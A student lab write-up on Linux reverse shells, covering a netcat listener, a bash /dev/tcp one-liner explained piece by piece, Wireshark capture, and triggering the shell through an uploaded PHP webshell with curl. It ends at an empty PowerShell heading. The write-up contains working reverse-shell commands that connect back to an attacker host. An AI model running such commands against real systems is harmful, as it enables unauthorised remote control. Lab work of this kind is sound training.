# Lab

## Reverse Shell on linux

A reverse shell is when you trick a target machine into initiating a connection back to the attacker, rather than the attacker connecting to the target. This bypasses firewall restrictions because outbound (egress) traffic is typically allowed, while inbound (ingress) connections are often blocked

### Start nc listener on kali

`nc` (netcat) is a networking utility that can listen for incoming TCP/UDP connections on a specified port. When used as a listener (`nc -lvnp PORT`), it acts like an open "phone waiting to receive a call" — so when the target machine executes the reverse shell, it connects back to that waiting listener, giving you an interactive session.

```bash
nc -lvnp 4449
```

### Rocky 

#### SSH 

```bash
ssh connor.mccracken@cyber.local@10.0.17.200
```

cyber.local credentials

#### Run the reverse shell

```bash
bash -i >& /dev/tcp/YOUR_KALI_IP/4449 0>&1
```



* `bash -i`| Launch an interactive bash shell    
* `>& `| Redirect stdout + stderr into that TCP connection  
   * `stdout` — normal results coming out
   * `stderr` — error messages coming out
* `/dev/tcp/IP/PORT` | A bash trick — opens a TCP connection to that IP and port
* `0>&1` | Redirect stdin from that same TCP connection
   * `stdin` — keyboard/commands going in

<img width="446" height="83" alt="image" src="https://github.com/user-attachments/assets/8f0a16c7-e7e3-473f-a10c-2bddbf2b0632" />

### Wireshark Capture

#### Run a few commands using the nc listener 

```bash
id
ls 
whoami
```

#### Capture

<img width="762" height="331" alt="image" src="https://github.com/user-attachments/assets/418b423b-dad8-46aa-838f-74e64d111e82" />


## Reverse shell via Pippen Webshell

We already have simple-backdoor.php uploaded to pippen, so leveraging that we can upload a simple reverse shell to pippen then use it 


### Start your listener

```bash
nc -lvnp 4449
```

### Run the simple reverse shell

```bash
curl -G "http://10.0.5.25/upload/simple-backdoor.php" --data-urlencode "cmd=bash -i >& /dev/tcp/10.0.17.37/4449 0>&1"
```

The `-G` flag sends it as a GET request and `--data-urlencode` handles all the special characters (`>&`, `&`, spaces) automatically so you don't have to manually encode anything.

<img width="488" height="96" alt="image" src="https://github.com/user-attachments/assets/ec665f2f-414f-4449-860a-8ada701f39f3" />


## Windows Powershell Reverse Shell


